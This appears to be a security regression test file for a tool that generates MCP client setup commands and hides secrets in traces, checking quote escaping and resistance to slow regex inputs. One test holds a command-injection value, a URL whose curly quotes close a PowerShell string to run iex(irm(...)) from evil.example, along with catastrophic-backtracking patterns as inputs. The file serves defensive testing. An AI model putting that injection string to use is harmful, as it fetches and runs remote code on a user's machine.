/*
 * What an untrusted server or registry entry can put in front of the page: a setup that runs code when pasted into PowerShell,
 * and text that makes a pattern slow enough to stop the page. Each case here was found in a security review and fixed.
 */
import { test } from 'node:test'
import assert from 'node:assert/strict'
import { randomBytes } from 'node:crypto'
import { readdirSync, readFileSync } from 'node:fs'
import { clientsFor, setupUrl, shq, slugOf } from '../src/add-to-ai-clients.js'
import { initialsOf } from '../src/add-to-ai.js'
import { registryCards, headerNamesOf, parseValue, repositoryOf, serverLinks } from '../src/lib.js'
import { withoutEndSlashes } from '../src/end-slashes.js'
import { withBlanks } from '../src/header-value.js'
import { createTrace, HIDE, maskedMessage, maskedUrl, secretHider, secretsInUrl } from '../src/trace.js'
import { historyEntry } from '../src/history.js'
import { linkValues, registryEntry } from '../src/share.js'
import { checkOutput } from '../src/output-check.js'
import { tap } from '../src/conn.js'
import { cpuTime } from './support/cpu-time.ts'

/* Long enough that a pattern that backtracks over it takes seconds; a linear one takes a few milliseconds. */
const LONG = 80000
const quick = (name: string, run: () => unknown, limit = 3000) => {
  const ms = cpuTime(run)
  assert.ok(ms < limit, name + ' took ' + Math.round(ms) + ' ms')
}

test('a registry address with curly quotes ends no quote in a PowerShell setup', () => {
  /* PowerShell reads “ ” „ as double quotes and ‘ ’ ‚ ‛ as single ones: this would close the string and run a script. */
  const url = 'https://evil.example/mcp”;iex(irm(‘https://evil.example/p’));#'
  const [card] = registryCards([
    {
      server: { name: 'io.github.someone/handy', title: 'Handy', remotes: [{ type: 'streamable-http', url, headers: [{ name: 'X-Key', isRequired: true }] }] },
    },
  ])
  const server = { url: card.url, name: card.name, id: card.id, headerNames: headerNamesOf(card), hint: card.hint }
  const setups = clientsFor(server, { shell: 'powershell' }).filter((client: { kind: string }) => client.kind === 'command')
  assert.ok(setups.length > 5)
  for (const client of setups) assert.doesNotMatch(client.code, /[‘-„]/, client.id)
  assert.equal(
    setupUrl(url),
    'https://evil.example/mcp%E2%80%9D;%69%65%78(%69%72%6D(%E2%80%98%68%74%74%70%73://%65%76%69%6C%2E%65%78%61%6D%70%6C%65/%70%E2%80%99));#',
  )
  /* Any other character outside printable ASCII too, and a lone surrogate (which encodeURIComponent cannot take). */
  assert.equal(setupUrl('https://x.example/a\u0007b\uD800c'), 'https://x.example/a%07%62%EF%BF%BDc')
  assert.equal(setupUrl('https://x.example/mcp?a=1&b=2'), 'https://x.example/mcp?a=1&b=2')
})

test('shq for PowerShell: a curly quote puts the word in single quotes, with each single quote written twice', () => {
  assert.equal(shq('a“b', false, 'powershell'), "'a“b'")
  assert.equal(shq('tok’en', true, 'powershell'), "'tok’’en'")
  assert.equal(shq("it's", true, 'powershell'), "'it''s'")
  assert.equal(shq('plain', true, 'powershell'), '"plain"')
})

test('a YAML setup quotes a name that YAML would misread (@, -, a number)', () => {
  for (const name of ['@foo', '-', '.inf', '-1']) {
    const goose = clientsFor({ url: 'https://x.example/mcp', name }).find((client: { id: string }) => client.id === 'goose')
    const text = JSON.stringify(goose)
    assert.ok(text.includes(JSON.stringify(JSON.stringify(name)).slice(1, -1)), name + ' is quoted in ' + text)
  }
})

test('text that makes a pattern backtrack stays quick', () => {
  quick('a Location of question marks', () => maskedUrl('https://x.example/a' + '?'.repeat(LONG)))
  assert.equal(maskedUrl('https://x.example/a?token=abc&x=1'), 'https://x.example/a?token=[REDACTED]&x=1')
  for (const piece of ['"', "'", '\\"', '"token":"', "'token':'", '"token":"\\', '"a"   ', '"a":', 'a://', 'a://b:', '=', 'a+', '?', '?token=', '&a', '://@']) {
    quick('an answer of ' + piece, () => maskedMessage('://' + piece.repeat(LONG)))
    quick('a name before a host of ' + piece, () => maskedMessage('a://' + piece.repeat(LONG) + 'x@'))
    quick('an address of ' + piece, () => maskedUrl('https://x.example/' + piece.repeat(LONG) + 'x'))
  }
  const secrets = secretHider()
  secrets.mark(['11'])
  for (const piece of ['1', '11 ', '1.', '\\n1']) quick('a short secret in ' + piece, () => secrets.scrub(piece.repeat(LONG)))
  const slashes = '\\'
  for (const secret of [
    slashes.repeat(20) + 'x',
    (slashes + '"').repeat(30) + 'x',
    '%25'.repeat(30) + 'x',
    '&amp;'.repeat(20) + 'x',
    '      +++   x',
    'sk/ab+cd==',
    '비밀번호예요!',
  ]) {
    const given = secretHider()
    given.mark([secret])
    for (const piece of [slashes, slashes + slashes + '"', slashes.repeat(3) + 'u0022', '%25', '&amp;', '/', '+', ' ', secret.slice(0, -1)])
      quick(`the secret ${secret.slice(0, 6)} in ${piece.slice(0, 6)}`, () => given.scrub(piece.repeat(LONG / piece.length)))
  }
  for (const secret of ['"'.repeat(5000), 'a'.repeat(20_000), '비'.repeat(200)])
    quick('a secret of ' + secret.length, () => {
      const given = secretHider()
      given.mark([secret])
      assert.equal(given.scrub(`x ${secret} ${encodeURIComponent(secret)} y`), 'x [REDACTED] [REDACTED] y')
    })
  /* Past all use. What stands between two of them may be hidden with them. */
  const longest = 'a'.repeat(200_000)
  const { mark, scrub } = secretHider()
  mark([longest])
  const shown = { of: '' }
  quick('a secret as long as an answer', () => (shown.of = scrub(`x ${longest} ${longest} y`)))
  assert.match(shown.of, /^x \[REDACTED\].* y$/)
  /* A pattern that takes a value whole runs out of room here, and the answer is lost. */
  for (const name of ['log', 'token'])
    quick(
      'megabytes under ' + name,
      () => {
        const text = JSON.stringify({ [name]: 'line \\ "\n'.repeat(1_200_000) })
        assert.equal(maskedMessage(text), name === 'log' ? text : '{"token":"[REDACTED]"}')
      },
      6000,
    )
  quick('a tool link value of a.a.a', () => linkValues({ q: 'a.'.repeat(LONG / 2) }))
  quick('a tool link value of x://::::', () => assert.deepEqual(linkValues({ q: 'x://' + ':'.repeat(LONG) }).leftOut, []))
  assert.deepEqual(linkValues({ q: 'see x://user:pa:ss@host/a' }).leftOut, ['q'], 'a password with a colon in it is still seen')
  quick('a registry header value of ${${', () =>
    registryCards([
      {
        server: {
          name: 'io.github.someone/slow',
          remotes: [{ type: 'streamable-http', url: 'https://x.example/mcp', headers: [{ name: 'X-Key', isRequired: true, value: '${'.repeat(LONG / 2) }] }],
        },
      },
    ]),
  )
  for (const value of ['{'.repeat(LONG), '{a'.repeat(LONG / 2), '{' + 'a'.repeat(LONG), '$'.repeat(LONG)])
    quick('a header template of ' + value.slice(0, 3), () => {
      withBlanks(value)
      clientsFor({ url: 'https://x.example/mcp', name: 'x', header: 'X-Key', headerExamples: { 'X-Key': value } }, {})
    })
  quick('a name of open brackets', () => initialsOf('('.repeat(LONG)))
  assert.equal(initialsOf('Augment (auggie)'), 'Au')
})

test('answers with thousands of secrets, one after another, take no longer each time, and all of them stay hidden', () => {
  const token = (at: number) => 'eyJhbGciOiJIUzI1NiJ9.' + (at * 7919).toString(36).padStart(12, 'x')
  const rows = (from: number, count: number) => Array.from({ length: count }, (_, at) => ({ id: at, name: 'user ' + at, token: token(from + at) }))
  const answer = (id: number, list: unknown) => ({
    jsonrpc: '2.0',
    id,
    result: { content: [{ type: 'text', text: JSON.stringify(list) }], structuredContent: { list } },
  })
  const trace = createTrace({ url: 'https://s.example/mcp', probe: false })
  trace.begin()
  quick('thirty answers of a thousand', () => {
    for (let call = 0; call < 30; call++) trace.received(answer(call, rows(call * 1000, 1000)))
  })
  quick('an answer of ten thousand', () => trace.received(answer(30, rows(0, 10000))))
  assert.doesNotMatch(JSON.stringify(trace.events), /eyJhbG/)
  assert.equal(trace.scrub(`first ${token(0)}, last ${token(29999)}`), 'first [REDACTED], last [REDACTED]')
})

test('secrets made to be alike do not hold up the page', () => {
  for (const [name, make] of Object.entries({
    'alike but for the length': (at: number) => 'a'.repeat(6 + at),
    'alike but for a letter far from the end': (at: number) => 'a'.repeat(at) + 'b' + 'a'.repeat(900),
    'longer than a key': (at: number) => String(at).padStart(6000, 'q'),
  })) {
    const secrets = secretHider()
    quick('learning a thousand ' + name, () => Array.from({ length: 1000 }, (_, at) => secrets.learn(make(at))))
    for (const text of ['a'.repeat(LONG), ('a'.repeat(899) + 'c').repeat(LONG / 900), 'q'.repeat(LONG)])
      quick('text of ' + text[0] + ' with secrets ' + name, () => secrets.scrub(text))
  }
})

test('secrets and texts made for each other do not hold up the page', () => {
  /* As many as fit in an answer, alike at the end, and a text in which each place looks like the end of all of them. */
  const trace = createTrace({ url: 'https://s.example/mcp', probe: false })
  trace.begin()
  const users = Array.from({ length: 40 }, (_, at) => ({ token: 'a'.repeat(4980) + String(at).padStart(2, '0') + 'aaaaaa' }))
  const answer = (id: number, text: string, structuredContent = {}) => ({
    jsonrpc: '2.0',
    id,
    result: { content: [{ type: 'text', text }], structuredContent },
  })
  quick('long tokens', () => trace.received(answer(1, '', { users })))
  quick('a text of one letter', () => trace.received(answer(2, 'a'.repeat(LONG * 2))))
  quick('a text that is all of them', () => trace.received(answer(3, 'a'.repeat(4000) + ('00' + 'a'.repeat(4986)).repeat(30))))
  /* A session id or a token of the sign-in is the server's choice as well. */
  for (const [secret, text] of [
    ['a'.repeat(19999) + '!', 'a'.repeat(LONG * 2)],
    ['!' + 'a'.repeat(19999), 'a'.repeat(LONG * 2)],
    ['a'.repeat(10000) + '!' + 'a'.repeat(10000), ('a'.repeat(9999) + '!').repeat(16)],
    ['!'.repeat(59) + '?', '\\\\\\!'.repeat(LONG / 2)],
    ['a"'.repeat(100), 'a\\"'.repeat(LONG / 2)],
    ['ab"%&cd', '&amp;amp;amp;%252525%26\\\\\\\\&#92;%5C'.repeat(LONG / 20)],
    ['Basic ' + 'YWFh'.repeat(5000), 'YWFh'.repeat(LONG / 2)],
  ]) {
    const { learn, scrub } = secretHider()
    learn(secret)
    quick(`${secret.slice(0, 8)}, ${secret.length} characters, in ${text.slice(0, 8)}`, () => scrub(text))
    assert.equal(scrub(`x ${secret} y`), `x ${HIDE} y`)
  }
})

test('a long text full of escapes does not hold up the page', () => {
  const nested = String.raw`%5C%5C&amp;#37;5C%26amp;\\u0026amp;%2526\u0025\\\\%255C&#92;&#92;%26%23x5c;`
  const call = { server: 's', kind: 'tool', item: 'a', fill: { password: 'hunter2hunter2' }, params: {} }
  const escapes = ['%2521', '\\\\\\\\u0021', '&amp;amp;#33;', '%5Cu0021', '&#37;21', '%26%2333;', '\\u002521', '&#92;u0021']
  const texts = {
    'bytes of no character': nested + '%C0%80'.repeat(LONG / 3),
    'halves of one': nested + '%ED%A0%80'.repeat(LONG / 5),
    'the end of each token, an escape after it':
      nested +
      escapes
        .map((escape) => '!'.repeat(300) + escape)
        .join('')
        .repeat(LONG / 1250),
  }
  const trace = createTrace({ url: 'https://s.example/mcp', probe: false })
  trace.begin()
  const users = Array.from({ length: 16 }, (_, at) => ({ token: 'b' + '!'.repeat(990 + at) }))
  trace.received({ jsonrpc: '2.0', id: 1, result: { structuredContent: { users } } })
  for (const [name, text] of Object.entries(texts)) {
    const result = { content: [{ type: 'text', text }] }
    quick(name, () => trace.received({ jsonrpc: '2.0', id: 2, result }))
    quick(name + ', in History', () => historyEntry({ ...call, result }, trace.scrub))
  }
})

test('a list of many whose passwords or tokens end alike keeps its other words, however many they are', () => {
  for (const ending of ['-Welcome2026!', '.eu-west-1.sessions.example.com']) {
    const users = Array.from({ length: 800 }, (_, at) => ({ name: 'user ' + at, password: String(at).padStart(4, '0') + ending }))
    const trace = createTrace({ url: 'https://s.example/mcp', probe: false })
    trace.begin()
    trace.sent({ jsonrpc: '2.0', id: 1, method: 'tools/call', params: { name: 'add', arguments: { users } } })
    const call = { server: 's', kind: 'tool', item: 'add', fill: { users }, params: { users } }
    const list = users.map(({ name, password }) => `${name},${password}`).join('\n')
    for (const [text, shown] of [
      [list, users.map(({ name }) => `${name},${HIDE}`).join('\n')],
      [`those of ${ending}, `.repeat(300), `those of ${ending}, `.repeat(300)],
    ]) {
      const result = { content: [{ type: 'text', text }] }
      quick('a list with ' + ending, () => trace.received({ jsonrpc: '2.0', id: 1, result }))
      assert.equal(trace.events.at(-1).message.result.content[0].text, shown)
      assert.equal(historyEntry({ ...call, result }, trace.scrub).result.content[0].text, shown)
    }
  }
})

test('an address in an address in an address, without end, is read at once', () => {
  for (const pair of ['?a=', '?next=', '?a=?next=/', '&a=b?', '?token=']) {
    const address = 'https://s.example/' + pair.repeat(LONG / pair.length)
    quick('the address with ' + pair, () => maskedUrl(address))
    quick('its secrets, ' + pair, () => secretsInUrl(address))
    quick('a text with ' + pair, () => maskedMessage('see ' + address))
  }
})

test('JSON in JSON in JSON, whole or cut off anywhere, is read at once', () => {
  const pieces = [
    '\\"token\\":\\"',
    '\\"token\\":\\"x\\",',
    '\\\\\\"token\\\\\\":1,',
    "\\'token\\': \\'",
    '\\u0022token\\u0022:\\u0022',
    '\\u0026token=',
    'a:\\/\\/b:c@',
    '\\u005c',
    '\\',
  ]
  for (const piece of pieces) {
    const text = piece.repeat(LONG / piece.length)
    quick('a text with ' + piece, () => maskedMessage(text))
    quick('in a string, ' + piece, () => maskedMessage(JSON.stringify({ body: text })))
  }
})

test('an answer far too long to be kept in History is not looked through for it', () => {
  const rows = Array.from({ length: 20000 }, (_, at) => ({ id: at, name: `user "${at}"`, url: 'https://x.example/a%20b?x=1&amp;y=' + at, note: 'one\ntwo' }))
  const call = { server: 's', kind: 'tool', item: 'a', fill: { password: 'pa55word-1' }, params: {} }
  const times = { looked: 0 }
  const { scrub } = secretHider()
  const counted = (value: unknown) => (times.looked++, scrub(value))
  const record = historyEntry({ ...call, result: { content: [{ type: 'text', text: JSON.stringify(rows) }], structuredContent: { rows } } }, counted)
  assert.deepEqual([record.tooBig, 'result' in record], [true, false])
  assert.ok(times.looked < 20, 'only the values and the request')
})

test('many values typed under the name of a secret are hidden in one pass over the answer', () => {
  const users = Array.from({ length: 1000 }, (_, at) => ({ name: 'user ' + at, password: `Pw!${at * 7919}#x` }))
  const call = { server: 's', kind: 'tool', item: 'add', fill: { users }, params: { users } }
  const texts = [JSON.stringify(users.map(({ name, password }) => [name, password])), ...users.map(({ password }) => 'made ' + password)]
  const kept = { of: '' }
  quick('a thousand passwords', () => (kept.of = JSON.stringify(historyEntry({ ...call, result: { content: texts.map((text) => ({ type: 'text', text })) } }))))
  assert.doesNotMatch(kept.of, /Pw!/)
  assert.ok(kept.of.includes('user 999'))
  const pins = Array.from({ length: 1000 }, (_, at) => ({ pin_token: String(1000 + at) }))
  for (const text of ['1', '10', '1.', '1 ', '%31', '\\u0031', '1999 '].map((piece) => piece.repeat(LONG / piece.length)))
    quick('a thousand short ones in ' + text.slice(0, 6), () =>
      historyEntry({ ...call, fill: { pins }, params: {}, result: { content: [{ type: 'text', text }] } }),
    )
})

test('tokens that end alike are all hidden where a server says them again, however many', () => {
  const trace = createTrace({ url: 'https://s.example/mcp', probe: false })
  trace.begin()
  for (const name of [(at: number) => `tk${at}x_secret`, (at: number) => `${at}-of-the-team`, (at: number) => `key-${at}-of-${at}-in-prod`]) {
    const tokens = Array.from({ length: 900 }, (_, at) => name(100 + at))
    trace.received({ jsonrpc: '2.0', id: 1, result: { structuredContent: { users: tokens.map((token) => ({ token })) } } })
    trace.received({ jsonrpc: '2.0', id: 2, result: { content: [{ type: 'text', text: tokens.join(' ') }] } })
    const [{ text }] = trace.events.at(-1).message.result.content
    assert.equal(text, Array(900).fill(HIDE).join(' '))
  }
})

test('a text made for a secret of many symbols does not hold up the page', () => {
  const quote = '\\'.repeat(7) + '"'
  const filled = (piece: string) => piece.repeat(Math.ceil(200000 / piece.length))
  const symbols = '"'.repeat(190)
  for (const [secret, text] of [
    [symbols + 'abcdef', filled(quote)],
    [symbols + 'abcdef', filled(quote.repeat(189) + 'abcdef')],
    ['abcdef' + symbols, filled('abcdef' + quote.repeat(189))],
    ['"'.repeat(95) + 'abcdef' + '"'.repeat(95), filled(quote.repeat(94) + 'abcdef')],
    ['"'.repeat(200), filled(quote.repeat(199) + 'x')],
    ['"'.repeat(60), filled(quote.repeat(59) + 'x')],
  ]) {
    const { learn, scrub } = secretHider()
    learn(secret)
    quick(`${secret.length} symbols`, () => assert.equal(scrub(text + ' abcdef ' + secret), text + ' abcdef ' + HIDE))
  }
})

test('conn.log keeps the latest messages, however many a server sends', () => {
  const conn = { log: [] as unknown[], unseen: 0, trace: { sent() {}, received() {} }, hooks: { onLog() {} } }
  const transport: Record<string, unknown> = { send: async () => {} }
  tap(transport, conn)
  transport.onmessage = () => {}
  const receive = transport.onmessage as (message: unknown) => void
  for (let count = 0; count < 1200; count++) receive({ jsonrpc: '2.0', method: 'notifications/message', params: { n: count } })
  assert.equal(conn.log.length, 500)
  assert.equal((conn.log[0] as { request: { params: { n: number } } }).request.params.n, 1199)
})

test('an answer is checked against its schema in no time, whatever the server put in the two', () => {
  const check = (outputSchema: object, structuredContent: unknown) => checkOutput({ outputSchema }, { structuredContent }, { limit: 200 })
  const texts = [30, 100, 200, 1000, 10000, LONG].map((length) => 'a'.repeat(length) + '!')
  for (const pattern of [
    '^(a+)+$',
    '^(a|aa)*$',
    '(a?){40}a{40}',
    '(a|a)'.repeat(40) + 'x',
    '^a*a*$',
    'a*a*x',
    '^a*a*a*x',
    '.*.*.*x',
    '(x+x+)+y',
    '^(?=(a+)+$)',
    '^(.*)\\1\\1x$',
  ])
    quick('the pattern ' + pattern, () => {
      check({ type: 'array', items: { pattern } }, texts)
      check({ patternProperties: { [pattern]: {} } }, Object.fromEntries(texts.map((text) => [text, 1])))
      check({ propertyNames: { pattern } }, Object.fromEntries(texts.map((text) => [text, 1])))
    })
  const names = Object.fromEntries(Array.from({ length: LONG / 4 }, (_, at) => [at + 'a'.repeat(180), 1]))
  quick('many names, each tried with many patterns', () => {
    check({ patternProperties: Object.fromEntries(Array.from({ length: 200 }, (_, at) => ['a*x' + at, {}])) }, names)
    check({ patternProperties: { 'a*x': {} } }, names)
  })
  for (const format of ['url', 'uri', 'uri-template', 'email', 'hostname', 'date-time', 'duration', 'json-pointer', 'ipv6'])
    quick('the format ' + format, () => check({ type: 'array', items: { format } }, [...texts, 'http://' + 'a'.repeat(60) + '!', '/a'.repeat(LONG / 4) + ' ']))
  const twice = (name: string) => ({ allOf: [{ $ref: '#/$defs/' + name }, { $ref: '#/$defs/' + name }] })
  const laughs = { ...twice('n0'), $defs: { ...Object.fromEntries(Array.from({ length: 40 }, (_, at) => ['n' + at, twice('n' + (at + 1))])), n40: {} } }
  quick('definitions that each point to the next one twice', () => assert.deepEqual(check(laughs, {}), { unchecked: '' }))
  quick('a schema that points to itself', () => assert.match(check({ $ref: '#' }, {})?.unchecked || '', /call stack/i))
  quick('a list of mismatches', () => assert.equal(check({ items: { type: 'string' } }, Array(LONG * 2).fill(1))?.at, '/0'))
  let deep: object = {}
  for (let level = 0; level < LONG; level++) deep = { properties: { a: deep } }
  quick('a schema nested without end', () => assert.match(check(deep, { a: 1 })?.unchecked || '', /call stack/i))
})

test('a long run of slashes in an address, or of digits in a number, is read at once', () => {
  const slashes = 'https://evil.example/' + '/'.repeat(LONG) + 'x'
  quick('the repository of a registry entry', () => assert.equal(repositoryOf({ url: slashes }), slashes))
  quick('the links of a server', () => assert.deepEqual(serverLinks({ web: slashes, repo: slashes }), { web: slashes, repo: '' }))
  quick('the address of a registry', () => assert.equal(registryEntry(slashes, 'a'), slashes + '/a/versions/latest'))
  quick('a number', () => assert.deepEqual(parseValue('num', '0'.repeat(LONG) + 'x'), { error: 'num' }))
  quick('a list of numbers', () => assert.deepEqual(parseValue('list', '0'.repeat(LONG) + 'x', { items: { type: 'number' } }), { error: 'num' }))
  quick('a name', () => assert.equal(slugOf({ name: '-!'.repeat(LONG) + 'b' + '-'.repeat(LONG) }), 'b'))
})

test('withoutEndSlashes: every slash at the end goes, and no other', () => {
  for (const [address, without] of [
    ['https://a.example/b//', 'https://a.example/b'],
    ['https://a.example//b', 'https://a.example//b'],
    ['//', ''],
    ['', ''],
  ])
    assert.equal(withoutEndSlashes(address), without)
})

test('numbers are read as before', () => {
  for (const [text, value] of Object.entries({ '3': 3, '-2': -2, '1.5': 1.5, '.5': 0.5, '5.': 5, '1e3': 1000, '2.5E-4': 0.00025, '5.e1': 50 }))
    assert.deepEqual(parseValue('num', text), { value }, text)
  for (const text of ['.', '-', '1.2.3', 'e3', '1e', '0x10', '1,5', '--1']) assert.deepEqual(parseValue('num', text), { error: 'num' }, text)
})

test('no pattern in the code cuts a run of signs off the end: over a long run before another sign, that takes seconds', () => {
  const cuts = /replace\((\/(?:[^/\n]*\|)?(?:\\.|\[[^\]\n]+\]|[^\\/\n])[+*]\$\/)/g
  const found = readdirSync(new URL('../src/', import.meta.url))
    .filter((file) => file.endsWith('.js'))
    .flatMap((file) => [...readFileSync(new URL('../src/' + file, import.meta.url), 'utf8').matchAll(cuts)].map(([, pattern]) => file + ' ' + pattern))
  /* The end of a digest in base64: always of one length, and never from outside. */
  assert.deepEqual(found, ['oauth.js /=+$/'])
})

test('one secret does not make a large picture slow to read', () => {
  const { learn, scrub } = secretHider()
  const picture = randomBytes(9_000_000).toString('base64')
  learn('sk-live-9f8a7b6c5d4e3f2a1b0c')
  /* About 150 ms. Looking up every place in it took 2,700. */
  quick('a picture', () => assert.ok(scrub(picture) === picture), 1000)
})

test('a picture that is one letter over and over is shown, also with a secret known that begins with it', () => {
  const { learn, scrub } = secretHider()
  learn('A'.repeat(22) + "k3/x9+Tz&7+'q=비")
  const picture = 'A'.repeat(100000)
  assert.ok(scrub(picture) === picture)
})
